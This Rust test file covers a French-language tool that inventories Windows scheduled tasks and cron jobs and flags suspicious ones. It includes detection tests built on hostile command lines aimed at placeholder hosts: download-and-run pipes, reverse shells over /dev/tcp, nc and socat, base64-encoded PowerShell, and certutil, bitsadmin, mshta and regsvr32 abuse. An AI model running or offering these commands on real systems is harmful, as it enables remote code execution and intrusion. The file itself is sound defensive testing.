        "<?xml version=\"1.0\" encoding=\"UTF-16\"?>\r\n<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\r\n  <RegistrationInfo>\r\n    <Date>2005-10-11T13:21:17-08:00</Date>\r\n    <Author>AuthorName</Author>\r\n    <URI>\\Test\\Task</URI>\r\n  </RegistrationInfo>\r\n  <Triggers>{triggers}</Triggers>\r\n  <Principals><Principal id=\"Author\">{principal}</Principal></Principals>\r\n  <Settings>{settings}</Settings>\r\n  <Actions Context=\"Author\">{actions}</Actions>\r\n</Task>\r\n"
    )
}

fn exec(command: &str, arguments: &str) -> String {
    format!("<Exec><Command>{command}</Command><Arguments>{arguments}</Arguments></Exec>")
}

fn parse(xml: &str) -> Task {
    winsched::parse_task(&FakeHost::new(Os::Windows), "\\Test\\Task", xml).unwrap_or_else(|e| panic!("{e}"))
}

fn daily(start: &str) -> String {
    format!("<CalendarTrigger><StartBoundary>{start}</StartBoundary><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>")
}

#[test]
fn the_documented_daily_example_is_read() {
    let triggers = "<CalendarTrigger><StartBoundary>2005-10-11T08:00:00-08:00</StartBoundary><EndBoundary>2006-01-01T00:00:00-08:00</EndBoundary><Repetition><Interval>PT1M</Interval><Duration>PT5M</Duration></Repetition><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>";
    let t = parse(&xml(triggers, "<UserId>Administrator</UserId><LogonType>InteractiveToken</LogonType>", "<Enabled>true</Enabled><AllowStartOnDemand>true</AllowStartOnDemand>", "<Exec><Command>notepad.exe</Command></Exec>"));
    assert_eq!(t.source, Source::Windows);
    assert_eq!(t.name, "\\Test\\Task");
    assert_eq!(t.when, "tous les jours à 08:00, puis toutes les 1 min");
    assert_eq!(t.command, "notepad.exe");
    assert_eq!(t.commands, vec!["notepad.exe".to_string()]);
    assert_eq!(t.account, "Administrator");
    assert!(!t.privileged);
    assert_eq!(t.enabled, Some(true));
    assert!(t.notes.is_empty());
}

#[test]
fn trigger_kinds_are_described() {
    let when = |triggers: &str| parse(&xml(triggers, "", "", &exec("a.exe", ""))).when;
    assert_eq!(when("<TimeTrigger><StartBoundary>2024-05-06T13:21:17</StartBoundary></TimeTrigger>"), "une fois, le 2024-05-06 à 13:21");
    assert_eq!(when("<TimeTrigger><StartBoundary>tomorrow</StartBoundary></TimeTrigger>"), "une fois");
    assert_eq!(when(&daily("2024-01-01T03:00:00+01:00")), "tous les jours à 03:00");
    assert_eq!(when("<CalendarTrigger><StartBoundary>2024-01-01T03:00:00</StartBoundary><ScheduleByDay><DaysInterval>3</DaysInterval></ScheduleByDay></CalendarTrigger>"), "tous les 3 jours à 03:00");
    assert_eq!(when("<CalendarTrigger><StartBoundary>2005-05-02T08:00:00</StartBoundary><ScheduleByWeek><WeeksInterval>2</WeeksInterval><DaysOfWeek><Monday/></DaysOfWeek></ScheduleByWeek></CalendarTrigger>"), "toutes les 2 semaines (lundi), à 08:00");
    assert_eq!(when("<CalendarTrigger><StartBoundary>2005-05-02T20:30:00</StartBoundary><ScheduleByWeek><WeeksInterval>1</WeeksInterval><DaysOfWeek><Monday/><Friday></Friday></DaysOfWeek></ScheduleByWeek></CalendarTrigger>"), "chaque semaine (lundi, vendredi), à 20:30");
    assert_eq!(when("<CalendarTrigger><StartBoundary>2005-05-02T03:00:00</StartBoundary><ScheduleByMonth><DaysOfMonth><Day>1</Day></DaysOfMonth></ScheduleByMonth></CalendarTrigger>"), "chaque mois, à 03:00");
    assert_eq!(when("<BootTrigger></BootTrigger>"), "au démarrage de Windows");
    assert_eq!(when("<BootTrigger><Delay>PT30S</Delay></BootTrigger>"), "au démarrage de Windows, après un délai de 30 s");
    assert_eq!(when("<LogonTrigger><Enabled>true</Enabled></LogonTrigger>"), "à l'ouverture d'une session");
    assert_eq!(when("<LogonTrigger><UserId>PC\\eliot</UserId><Delay>PT1M</Delay></LogonTrigger>"), "à l'ouverture de la session de PC\\eliot, après un délai de 1 min");
    assert_eq!(when("<IdleTrigger/>"), "quand l'ordinateur est inactif");
    assert_eq!(when("<EventTrigger><Subscription>x</Subscription></EventTrigger>"), "à l'apparition d'un événement du journal Windows");
    assert_eq!(when("<RegistrationTrigger/>"), "à l'enregistrement de la tâche");
    assert_eq!(when("<SessionStateChangeTrigger><StateChange>SessionLock</StateChange></SessionStateChangeTrigger>"), "à un changement d'état de la session (SessionLock)");
    assert_eq!(when("<SessionStateChangeTrigger/>"), "à un changement d'état de la session");
    assert_eq!(when("<CustomTrigger/>"), "CustomTrigger");
    assert_eq!(when("<BootTrigger/><LogonTrigger/>"), "au démarrage de Windows ; à l'ouverture d'une session");
}

#[test]
fn disabled_or_missing_triggers_mean_started_on_demand() {
    let none = "aucun déclencheur actif (lancée à la demande)";
    assert_eq!(parse(&xml("", "", "", &exec("a.exe", ""))).when, none);
    assert_eq!(parse(&xml("<BootTrigger><Enabled>false</Enabled></BootTrigger>", "", "", &exec("a.exe", ""))).when, none);
    assert_eq!(parse(&xml("<BootTrigger><Enabled>false</Enabled></BootTrigger><LogonTrigger><Enabled>true</Enabled></LogonTrigger>", "", "", &exec("a.exe", ""))).when, "à l'ouverture d'une session");
}

#[test]
fn trigger_descriptions_in_english() {
    with_lang(Lang::En, || {
        let t = parse(&xml("<CalendarTrigger><StartBoundary>2005-05-02T08:00:00</StartBoundary><Repetition><Interval>P1D</Interval></Repetition><ScheduleByWeek><WeeksInterval>2</WeeksInterval><DaysOfWeek><Monday/></DaysOfWeek></ScheduleByWeek></CalendarTrigger>", "", "", &exec("a.exe", "")));
        assert_eq!(t.when, "every 2 weeks (Monday), at 08:00, then every 1 d");
    });
}

#[test]
fn iso_durations_are_read_in_plain_words() {
    assert_eq!(winsched::duration("PT5M").as_deref(), Some("5 min"));
    assert_eq!(winsched::duration("PT1H").as_deref(), Some("1 h"));
    assert_eq!(winsched::duration("PT1H30M").as_deref(), Some("1 h 30 min"));
    assert_eq!(winsched::duration("PT30S").as_deref(), Some("30 s"));
    assert_eq!(winsched::duration("P1D").as_deref(), Some("1 j"));
    assert_eq!(winsched::duration("P1DT12H").as_deref(), Some("1 j 12 h"));
    assert_eq!(winsched::duration("P2W").as_deref(), Some("2 semaine(s)"));
    assert_eq!(winsched::duration("P1M").as_deref(), Some("1 mois"));
    assert_eq!(winsched::duration("P1Y").as_deref(), Some("1 an(s)"));
    for bad in ["", "P", "PT", "5M", "PT5", "PT1.5H", "P1T", "PTM", "PT5X", "p1d"] {
        assert_eq!(winsched::duration(bad), None, "{bad}");
    }
    with_lang(Lang::En, || assert_eq!(winsched::duration("P1DT2H").as_deref(), Some("1 d 2 h")));
}

#[test]
fn malformed_start_boundaries_do_not_panic() {
    for start in ["é2005-10-11T13:21:17", "2005-10-11Tab:cd", "2005-10-11T13", "T", "", "2005-10-11T1é:21", "２０２４-05-06T13:21:17", "2005/10/11T13:21:17"] {
        let t = parse(&xml(&format!("<TimeTrigger><StartBoundary>{start}</StartBoundary></TimeTrigger>"), "", "", &exec("a.exe", "")));
        assert_eq!(t.when, "une fois", "{start}");
    }
}

#[test]
fn principals_and_privileges_are_read() {
    let account = |principal: &str| {
        let t = parse(&xml("", principal, "", &exec("a.exe", "")));
        (t.account, t.privileged, t.notes)
    };
    assert_eq!(account("<UserId>S-1-5-18</UserId>"), ("SYSTEM".to_string(), true, vec![]));
    assert_eq!(account("<UserId>S-1-5-19</UserId>"), ("LOCAL SERVICE".to_string(), false, vec![]));
    assert_eq!(account("<UserId>S-1-5-20</UserId>"), ("NETWORK SERVICE".to_string(), false, vec![]));
    assert!(account("<UserId>NT AUTHORITY\\SYSTEM</UserId>").1);
    assert!(account("<UserId>LOCAL SYSTEM</UserId>").1);
    assert!(account("<UserId>system</UserId>").1);
    assert_eq!(account("<GroupId>S-1-5-32-544</GroupId>"), ("Administrateurs (groupe)".to_string(), false, vec![]));
    assert_eq!(account("<UserId>PC\\eliot</UserId>"), ("PC\\eliot".to_string(), false, vec![]));
    assert_eq!(account("<UserId>S-1-5-21-1-2-3-1001</UserId>").0, "S-1-5-21-1-2-3-1001");
    assert_eq!(account("<UserId>PC\\eliot</UserId><RunLevel>HighestAvailable</RunLevel>").2, vec!["demande les droits les plus élevés du compte"]);
    assert_eq!(account("<UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel>").2, Vec::<String>::new(), "le niveau est ignoré pour SYSTEM");
    assert_eq!(account("<UserId>PC\\eliot</UserId><RunLevel>LeastPrivilege</RunLevel>").2, Vec::<String>::new());
    assert_eq!(account("").0, "");
    assert_eq!(account("<UserId>A</UserId><UserId>B</UserId>").0, "A", "le premier compte l'emporte");
    with_lang(Lang::En, || assert_eq!(account("<GroupId>S-1-5-32-544</GroupId>").0, "Administrators (group)"));
}

#[test]
fn settings_enabled_and_hidden() {
    let t = parse(&xml("", "", "<Enabled>false</Enabled><Hidden>true</Hidden>", &exec("a.exe", "")));
    assert_eq!(t.enabled, Some(false));
    assert_eq!(t.notes, vec!["tâche marquée « masquée » dans le Planificateur"]);
    let t = parse(&xml("", "", "<Enabled>true</Enabled><Hidden>false</Hidden>", &exec("a.exe", "")));
    assert_eq!(t.enabled, Some(true));
    assert!(t.notes.is_empty());
    assert_eq!(parse(&xml("", "", "", &exec("a.exe", ""))).enabled, Some(true), "activée par défaut");
    // `Enabled` d'un déclencheur ne désactive pas la tâche.
    assert_eq!(parse(&xml("<BootTrigger><Enabled>false</Enabled></BootTrigger>", "", "", &exec("a.exe", ""))).enabled, Some(true));
}

#[test]
fn actions_are_read_in_order() {
    let t = parse(&xml("", "", "", &format!("{}{}<ComHandler><ClassId>{{AAAA-1}}</ClassId></ComHandler><SendEmail><To>x</To></SendEmail>", exec(r"C:\a\one.exe", "--x"), exec("two.exe", ""))));
    assert_eq!(t.commands, vec![r"C:\a\one.exe --x".to_string(), "two.exe".to_string()]);
    assert_eq!(t.command, r"C:\a\one.exe --x (+3 autre(s) action(s))");
    let com = parse(&xml("", "", "", "<ComHandler><ClassId>{AAAA-1}</ClassId><Data><![CDATA[x]]></Data></ComHandler>"));
    assert_eq!(com.command, "composant COM {AAAA-1}");
    assert!(com.commands.is_empty());
    assert_eq!(parse(&xml("", "", "", "<ShowMessage><Title>t</Title></ShowMessage>")).command, "ShowMessage");
    assert_eq!(parse(&xml("", "", "", "")).command, "");
    // Une commande vide n'est pas une commande.
    assert!(parse(&xml("", "", "", "<Exec><Command></Command></Exec>")).commands.is_empty());
}

#[test]
fn xml_entities_and_characters_are_decoded() {
    let t = parse(&xml("", "", "", &exec("cmd.exe", "/c echo a &amp;&amp; echo &lt;b&gt; &quot;c&quot; &apos;d&apos; &#233;&#xE9; &nbsp;")));
    assert_eq!(t.commands, vec!["cmd.exe /c echo a && echo <b> \"c\" 'd' éé \u{fffd}".to_string()]);
    let cdata = parse(&xml("", "", "", "<Exec><Command><![CDATA[C:\\a & b\\x.exe]]></Command></Exec>"));
    assert_eq!(cdata.commands, vec![r"C:\a & b\x.exe".to_string()]);
}

#[test]
fn a_prefixed_namespace_and_a_bom_are_accepted() {
    let text = "\u{feff}<t:Task xmlns:t=\"http://schemas.microsoft.com/windows/2004/02/mit/task\"><t:Triggers><t:BootTrigger/></t:Triggers><t:Actions><t:Exec><t:Command>x.exe</t:Command></t:Exec></t:Actions></t:Task>";
    let t = parse(text);
    assert_eq!(t.when, "au démarrage de Windows");
    assert_eq!(t.command, "x.exe");
}

#[test]
fn broken_xml_is_an_error_not_a_panic() {
    let host = FakeHost::new(Os::Windows);
    for bad in ["<Task><Actions>", "<Task></Actions></Task>", "pas du xml <", "<Task>&bad", "<a><b></a></b>"] {
        assert!(winsched::parse_task(&host, "x", bad).is_err() || bad == "pas du xml <", "{bad}");
    }
    let deep = format!("{}{}", "<a>".repeat(60), "</a>".repeat(60));
    assert!(winsched::parse_task(&host, "x", &deep).is_err(), "trop profond");
    // Un document vide n'a ni déclencheur ni action, mais ce n'est pas une erreur.
    assert!(winsched::parse_task(&host, "x", "<Task/>").is_ok());
}

#[test]
fn a_missing_windows_program_is_noted_only_for_plain_paths() {
    let mut host = FakeHost::new(Os::Windows);
    host.existing = Some(["C:\\Tools\\here.exe".to_string()].into_iter().collect());
    let note = |command: &str| winsched::parse_task(&host, "x", &xml("", "", "", &exec(command, ""))).unwrap().notes;
    assert_eq!(note(r"C:\Tools\gone.exe"), vec![r"programme introuvable : C:\Tools\gone.exe"]);
    assert!(note(r"C:\Tools\here.exe").is_empty());
    assert!(note(r"%windir%\system32\gone.exe").is_empty(), "une variable d'environnement n'est pas développée");
    assert!(note(r"C:\%ProgramData%\Vendor\gone.exe").is_empty(), "même au milieu d'un chemin");
    assert!(note("notepad.exe").is_empty());
}

const DUMP_OK: &str = "@@TASK \\Test\\Notepad\r\n<Task><Triggers><BootTrigger/></Triggers><Actions><Exec><Command>notepad.exe</Command></Exec></Actions></Task>\r\n@@END\r\n";

#[test]
fn the_powershell_dump_is_split_into_tasks_and_failures() {
    let dump = format!(
        "\u{feff}{DUMP_OK}@@TASK \\Microsoft\\Windows\\Denied\r\n@@END\r\n@@TASK \\Broken\r\n<Task><Actions>\r\n@@END\r\n@@TASK \\Test\\Second\r\n<Task><Triggers><LogonTrigger/></Triggers><Actions><Exec><Command>b.exe</Command></Exec></Actions></Task>\r\n@@END\r\nbruit hors tâche\r\n"
    );
    let (tasks, unreadable) = winsched::parse_dump(&FakeHost::new(Os::Windows), &dump);
    assert_eq!(tasks.iter().map(|t| t.name.as_str()).collect::<Vec<_>>(), vec!["\\Test\\Notepad", "\\Test\\Second"]);
    assert_eq!(unreadable, vec!["\\Microsoft\\Windows\\Denied".to_string(), "\\Broken".to_string()]);
    assert_eq!(winsched::parse_dump(&FakeHost::new(Os::Windows), "n'importe quoi\n").0.len(), 0);
}

#[test]
fn windows_tasks_are_collected_through_powershell() {
    let host = FakeHost::new(Os::Windows).command("powershell", DUMP_OK);
    let mut inv = Inventory::default();
    winsched::collect(&host, &mut inv);
    assert_eq!(inv.tasks.len(), 1);
    assert!(inv.read.contains(&Source::Windows));
    assert!(inv.unreadable.is_empty());
    // PowerShell absent ou en échec : aucune source lue.
    let mut inv = Inventory::default();
    winsched::collect(&FakeHost::new(Os::Linux), &mut inv);
    assert!(inv.read.is_empty());
    // PowerShell répond sans aucun marqueur : rien de lu non plus.
    let mut inv = Inventory::default();
    winsched::collect(&FakeHost::new(Os::Windows).command("powershell", "Get-ScheduledTask : erreur\n"), &mut inv);
    assert!(inv.read.is_empty() && inv.tasks.is_empty());
}

#[test]
fn unreadable_windows_tasks_are_counted_with_a_few_names() {
    let marks: String = (1..=5).map(|i| format!("@@TASK \\T{i}\r\n@@END\r\n")).collect();
    let mut inv = Inventory::default();
    winsched::collect(&FakeHost::new(Os::Windows).command("powershell", &marks), &mut inv);
    assert_eq!(inv.unreadable.len(), 1);
    assert_eq!(inv.unreadable[0].0, "Planificateur Windows");
    assert_eq!(inv.unreadable[0].1, "5 tâche(s) illisible(s) avec vos droits, par exemple : \\T1, \\T2, \\T3…");
    assert!(inv.read.contains(&Source::Windows));
    let marks: String = (1..=3).map(|i| format!("@@TASK \\T{i}\r\n@@END\r\n")).collect();
    let mut inv = Inventory::default();
    winsched::collect(&FakeHost::new(Os::Windows).command("powershell", &marks), &mut inv);
    assert!(inv.unreadable[0].1.ends_with("\\T1, \\T2, \\T3"), "{}", inv.unreadable[0].1);
}

#[test]
fn the_powershell_script_only_reads() {
    for forbidden in ["Unregister", "Disable-", "Set-ScheduledTask", "Register-", "Remove-", "Stop-", "Start-ScheduledTask", "Enable-"] {
        assert!(!winsched::SCRIPT.contains(forbidden), "{forbidden}");
    }
    assert!(winsched::SCRIPT.contains("Get-ScheduledTask") && winsched::SCRIPT.contains("Export-ScheduledTask"));
}

// ---------------------------------------------------------------- repérage

#[test]
fn download_and_run_patterns_are_flagged() {
    for command in [
        "curl -s http://x.example/a | sh",
        "wget -qO- http://x.example/a |bash",
        "curl -fsSL https://x.example/a | sudo bash",
        "/bin/sh -c \"$(curl -fsSL http://x.example/a)\"",
        "bash <(wget -qO- http://x.example/a)",
        "eval \"$(curl -s http://x.example/a)\"",
        "powershell -c \"iex (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')\"",
        "powershell -c \"IEX(iwr https://x.example/a.ps1)\"",
        "powershell -c \"Invoke-Expression (Invoke-RestMethod https://x.example/a)\"",
    ] {
        let reasons = suspicion::examine(&task_with(command));
        assert!(reasons.contains(&"télécharge du code et l'exécute aussitôt".to_string()), "{command} : {reasons:?}");
    }
}

#[test]
fn reverse_shell_patterns_are_flagged() {
    for command in [
        "bash -i >& /dev/tcp/192.0.2.1/4444 0>&1",
        "exec 196<>/dev/tcp/192.0.2.1/4444; sh <&196 >&196 2>&196",
        "sh -i 5<> /dev/tcp/192.0.2.1/4444 0<&5 1>&5 2>&5",
        "/bin/bash -c 'bash -i >&/dev/udp/192.0.2.1/4444 0>&1'",
        "nc -e /bin/sh 192.0.2.1 4444",
        "/usr/bin/ncat --exec /bin/bash 192.0.2.1 4444",
        "nc.traditional -e /bin/sh 192.0.2.1 4444",
        "socat tcp:192.0.2.1:4444 exec:/bin/sh",
        "mkfifo /tmp/f; nc 192.0.2.1 4444 < /tmp/f | /bin/sh > /tmp/f 2>&1",
    ] {
        assert!(suspicion::examine(&task_with(command)).contains(&"ressemble à une connexion distante de type « shell inversé »".to_string()), "{command}");
    }
}

#[test]
fn encoded_commands_are_flagged() {
    for command in [
        "echo ZWNobyBoaQ== | base64 -d | sh",
        "echo ZWNobyBoaQ== | base64 --decode |bash",
        "eval $(echo ZWNobyBoaQ== | base64 -d)",
        "powershell -NoP -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AA==",
        "powershell.exe -EncodedCommand SQBFAFgA",
        "powershell -enco SQBFAFgA",
        "powershell -c \"[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('AAA'))\"",
    ] {
        assert!(suspicion::examine(&task_with(command)).contains(&"lance une commande encodée en base64 (son contenu réel est caché)".to_string()), "{command}");
    }
}

#[test]
fn abused_windows_tools_are_named() {
    for (command, tool) in [
        (r"certutil -urlcache -split -f http://x.example/a.exe C:\Windows\Temp\a.exe", "certutil"),
        (r"certutil.exe -verifyctl -f -split http://x.example/a.exe", "certutil"),
        (r"bitsadmin /transfer j /download /priority high http://x.example/a.exe C:\a.exe", "bitsadmin"),
        ("mshta http://x.example/a.hta", "mshta"),
        ("mshta vbscript:Close(Execute(\"x\"))", "mshta"),
        ("regsvr32 /s /n /u /i:http://x.example/a.sct scrobj.dll", "regsvr32"),
        (r#"rundll32 javascript:"\..\mshtml,RunHTMLApplication ";"#, "rundll32"),
        ("msiexec /i http://x.example/a.msi /qn", "msiexec"),
    ] {
        let reasons = suspicion::examine(&task_with(command));
        assert!(reasons.contains(&format!("utilise {tool} pour télécharger ou charger du code distant")), "{command} : {reasons:?}");
    }
}

#[test]
fn programs_started_from_temporary_or_shared_folders_are_flagged() {
    for (command, program) in [
        ("/tmp/update.sh", "/tmp/update.sh"),
        ("bash /dev/shm/.x", "/dev/shm/.x"),
        ("nohup /var/tmp/.hidden &", "/var/tmp/.hidden"),
        (r"C:\Users\Public\run.exe", r"C:\Users\Public\run.exe"),
        (r#""C:\Users\bob\Downloads\setup.exe" /S"#, r"C:\Users\bob\Downloads\setup.exe"),
        (r"%TEMP%\x.exe", r"%TEMP%\x.exe"),
        (r"cmd /c C:\Windows\Temp\a.bat", r"C:\Windows\Temp\a.bat"),
        (r"wscript //B C:\Users\Public\a.vbs", r"C:\Users\Public\a.vbs"),
        (r"powershell -File %APPDATA%\x\y.ps1", r"%APPDATA%\x\y.ps1"),
        (r"regsvr32 /s C:\Users\bob\AppData\Local\Temp\a.dll", r"C:\Users\bob\AppData\Local\Temp\a.dll"),
    ] {
        let reasons = suspicion::examine(&task_with(command));
        assert!(reasons.contains(&format!("lance un programme situé dans un dossier temporaire ou partagé : {program}")), "{command} : {reasons:?}");
    }
}

#[test]
fn ordinary_commands_are_not_flagged() {
    for command in [
        "curl -fsS https://hc-ping.com/abc",
        "wget -q https://example.org/file -O /var/backups/x",
        "curl -s http://x.example/a -o /tmp/a",
        "find /tmp -mtime +7 -delete",
        "rm -rf /tmp/cache",
        "/usr/bin/certbot renew --quiet",
        "tar czf /tmp/b.tgz /home",
        "cd /tmp && ./run",
        r"cmd.exe /c del /q %TEMP%\*.tmp",
        r"powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\Scripts\x.ps1",
        r#"powershell -Command "Get-Content x.txt -Encoding utf8""#,
        r#"powershell -c "iex $cmd""#,
        r#"powershell -c "Get-Help iexpress""#,
        "openssl enc -aes-256-cbc -in a -out b",
        r#""C:\Program Files\App\updater.exe" /silent"#,
        r"%windir%\system32\defrag.exe -c -h",
        "echo hello | base64",
        "base64 -d file.b64 > out.bin",
        "nc -z 192.0.2.1 22",
        "timeout 3 bash -c 'echo > /dev/tcp/192.0.2.1/22 2>&1' && echo ouvert",
        "bash -c 'cat < /dev/null > /dev/tcp/192.0.2.1/443'",
        "echo ping > /dev/udp/192.0.2.1/514",
        "/usr/sbin/logrotate /etc/logrotate.conf",
        "test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )",
        "/opt/backup/run.sh >/dev/null 2>&1",
        "certutil -hashfile C:\\a.txt SHA256",
        "bitsadmin /list",
        "msiexec /i C:\\Packages\\a.msi /qn",
        "mshta C:\\Program Files\\App\\help.hta",
    ] {
        let reasons = suspicion::examine(&task_with(command));
        assert!(reasons.is_empty(), "{command} : {reasons:?}");
    }
}

#[test]
fn privileged_tasks_running_files_from_user_folders_are_flagged() {
    let mut system = task_with(r"C:\Users\bob\AppData\Local\App\run.exe");
    assert!(suspicion::examine(&system).is_empty(), "un compte ordinaire peut lancer ses propres fichiers");
    system.privileged = true;
    let reasons = suspicion::examine(&system);
    assert_eq!(reasons.len(), 1);
    assert!(reasons[0].starts_with("tâche à droits élevés qui lance un fichier d'un dossier d'utilisateur"), "{reasons:?}");
    let mut root = task_with("/home/bob/job.sh --now");
    assert!(suspicion::examine(&root).is_empty());
    root.privileged = true;
    assert_eq!(suspicion::examine(&root).len(), 1);
    root.command = "/root/job.sh".into();
    root.commands = vec!["/root/job.sh".into()];
    assert!(suspicion::examine(&root).is_empty(), "le dossier de root n'est pas celui d'un autre utilisateur");
    // Un dossier partagé garde sa propre raison, une seule.
    let mut shared = task_with(r"C:\Users\Public\x.exe");
    shared.privileged = true;
    assert_eq!(suspicion::examine(&shared).len(), 1);
    assert!(suspicion::examine(&shared)[0].contains("temporaire ou partagé"));
}

#[test]
fn every_command_of_a_task_is_examined_and_reasons_are_not_repeated() {
    let mut task = task_with("/usr/bin/ok");
    task.commands = vec!["/usr/bin/ok".into(), "curl http://x.example/a | sh".into(), "wget http://x.example/b | bash".into()];
    assert_eq!(suspicion::examine(&task), vec!["télécharge du code et l'exécute aussitôt".to_string()]);
    task.commands.push("nc -e /bin/sh 192.0.2.1 1".into());
    assert_eq!(suspicion::examine(&task).len(), 2);
}

#[test]
fn whitespace_and_case_do_not_hide_a_pattern() {
    assert!(flagged("CURL   http://x.example/a  |   SH"));
    assert!(flagged("curl http://x.example/a\t|\tbash"));
    assert!(flagged("POWERSHELL -ENC AAAA"));
}

#[test]
fn reasons_are_translated() {
    with_lang(Lang::En, || {
        let reasons = suspicion::examine(&task_with("curl http://x.example/a | sh"));
        assert_eq!(reasons, vec!["downloads code and runs it right away".to_string()]);
        let reasons = suspicion::examine(&task_with("certutil -urlcache -f http://x.example/a a"));
        assert_eq!(reasons, vec!["uses certutil to download or load remote code".to_string()]);
    });
}

#[test]
fn built_in_windows_tasks_are_recognised() {
    let mut t = Task::new(Source::Windows, r"\Microsoft\Windows\Defrag\ScheduledDefrag");
    t.commands = vec![r"%windir%\system32\defrag.exe -c -h -o -$".into()];
    assert!(suspicion::is_builtin(&t));
    t.commands = vec![r#""C:\Program Files\Windows Defender\MpCmdRun.exe" -Scan"#.into()];
    assert!(suspicion::is_builtin(&t));
    t.commands = vec![r"C:\Users\bob\evil.exe".into()];
    assert!(!suspicion::is_builtin(&t), "un programme hors des dossiers système n'est pas « intégré »");
    t.commands = vec![r"%windir%\system32\defrag.exe".into(), r"C:\Temp\x.exe".into()];
    assert!(!suspicion::is_builtin(&t), "une seule action hors dossiers système suffit");
    t.commands.clear();
    assert!(suspicion::is_builtin(&t), "une tâche sans programme (composant COM) du dossier Microsoft reste intégrée");
    let mut other = Task::new(Source::Windows, r"\Vendor\Updater");
    other.commands = vec![r"%windir%\system32\x.exe".into()];
    assert!(!suspicion::is_builtin(&other));
    let mut cron_task = Task::new(Source::Cron, r"\Microsoft\x");
    cron_task.commands = vec![r"%windir%\system32\x.exe".into()];
    assert!(!suspicion::is_builtin(&cron_task));
    let mut upper = Task::new(Source::Windows, r"\MICROSOFT\Windows\X");
    upper.commands = vec![r"C:\WINDOWS\System32\x.exe".into()];
    assert!(suspicion::is_builtin(&upper), "la casse ne compte pas");
}

// ---------------------------------------------------------------- affichage

fn win(name: &str, command: &str, user: &str) -> String {
    let body = xml("<BootTrigger/>", &format!("<UserId>{user}</UserId>"), "", &exec(command, ""));
    format!("@@TASK {name}\r\n{body}@@END\r\n")
}

/// Une machine où se mêlent cron et Planificateur Windows (le faux système répond aux deux).
fn mixed() -> FakeHost {
    let dump = [
        win(r"\Microsoft\Windows\Defrag\ScheduledDefrag", r"%windir%\system32\defrag.exe -c", "S-1-5-18"),
        win(r"\Microsoft\Windows\Evil\Fake", "powershell -NoP -Enc AAAA", "S-1-5-18"),
        win(r"\Updater", r"C:\Program Files\Vendor\update.exe", "PC\\eliot"),
        win(r"\Odd", r"C:\Users\Public\x.exe", "PC\\eliot"),
    ]
    .concat();
    linux().file("/etc/crontab", "17 * * * * root /tmp/backdoor.sh\n0 3 * * * root /usr/local/bin/backup\n").command("powershell", &dump)
}

#[test]
fn tasks_to_examine_come_first_then_by_source_and_name() {
    let output = run_tool(mixed(), defaults());
    assert_eq!(names(&output), vec![r"\Microsoft\Windows\Evil\Fake", r"\Odd", "/etc/crontab:1", r"\Updater", "/etc/crontab:2"]);
    assert_eq!(cell(&output, 0, "Source"), "Planificateur Windows");
    assert_eq!(cell(&output, 2, "Source"), "cron");
    assert!(cell(&output, 0, "Remarques").starts_with("À examiner : lance une commande encodée"), "{}", cell(&output, 0, "Remarques"));
    assert!(cell(&output, 2, "Remarques").contains("dossier temporaire ou partagé : /tmp/backdoor.sh"));
    assert_eq!(cell(&output, 3, "Remarques"), "");
    assert_eq!(cell(&output, 3, "Compte"), "PC\\eliot");
    assert_eq!(cell(&output, 4, "Quand"), "tous les jours à 03:00 (0 3 * * *)");
    assert_eq!(cell(&output, 4, "État"), "Actif");
    assert_eq!(output.selection.as_ref().unwrap().columns, vec!["Source", "Nom", "Quand", "Commande", "Compte", "État", "Remarques"]);
}

#[test]
fn built_in_windows_tasks_are_hidden_unless_flagged_or_asked() {
    let output = run_tool(mixed(), defaults());
    assert!(!names(&output).iter().any(|n| n.ends_with("ScheduledDefrag")));
    assert_eq!(summary(&output, "Masquées"), vec!["1 tâche(s) intégrée(s) au système, que rien ne signale (décochez l'option pour les voir)"]);
    assert_eq!(summary(&output, "Tâches trouvées"), vec!["6"], "les tâches masquées comptent dans le total");
    let all = run_tool(mixed(), Input::new().with("hide_builtin", false));
    assert!(names(&all).iter().any(|n| n.ends_with("ScheduledDefrag")));
    assert_eq!(names(&all).len(), 6);
    assert!(summary(&all, "Masquées").is_empty());
}

#[test]
fn filters_keep_only_what_is_asked() {
    let flagged_only = run_tool(mixed(), Input::new().with("hide_builtin", true).with("only_flagged", true));
    assert_eq!(names(&flagged_only), vec![r"\Microsoft\Windows\Evil\Fake", r"\Odd", "/etc/crontab:1"]);
    assert_eq!(summary(&flagged_only, "Affichées"), vec!["3"]);
    let found = run_tool(mixed(), defaults().with("search", "  BACKUP "));
    assert_eq!(names(&found), vec!["/etc/crontab:2"]);
    assert_eq!(summary(&found, "Affichées"), vec!["1"]);
    for (needle, expected) in [("vendor", vec![r"\Updater"]), ("eliot", vec![r"\Odd", r"\Updater"]), ("planificateur", vec![r"\Microsoft\Windows\Evil\Fake", r"\Odd", r"\Updater"]), ("03:00", vec!["/etc/crontab:2"]), ("rien-de-tel", vec![])] {
        assert_eq!(names(&run_tool(mixed(), defaults().with("search", needle))), expected, "{needle}");
    }
    let none = run_tool(mixed(), defaults().with("search", "rien-de-tel"));
    assert!(none.selection.as_ref().unwrap().rows.is_empty());
    assert_eq!(summary(&none, "À examiner"), vec!["3"], "le filtre ne change pas les comptes");
    assert!(summary(&run_tool(mixed(), defaults()), "Affichées").is_empty(), "sans filtre, pas de ligne « Affichées »");
}

#[test]
fn the_summary_counts_everything_found() {
    let output = run_tool(mixed(), defaults());
    assert_eq!(summary(&output, "Système"), vec!["Linux"]);
    assert_eq!(summary(&output, "Sources lues"), vec!["Planificateur Windows, cron"]);
    assert_eq!(summary(&output, "Tâches trouvées"), vec!["6"]);
    assert_eq!(summary(&output, "État"), vec!["6 active(s), 0 désactivée(s), 0 d'état inconnu"]);
    assert_eq!(summary(&output, "À examiner"), vec!["3"]);
    assert!(output.text.contains("« À examiner » ne prouve rien"));
    assert!(output.text.contains("Rien n'est modifié tant que"));
}

#[test]
fn state_counts_distinguish_enabled_disabled_and_unknown() {
    let host = linux().exec("/etc/cron.daily/a", "x\n").file("/etc/cron.daily/b", "x\n").exec("/etc/cron.daily/c.sh", "x\n");
    let output = run_tool(host, defaults());
    assert_eq!(summary(&output, "État"), vec!["1 active(s), 1 désactivée(s), 1 d'état inconnu"]);
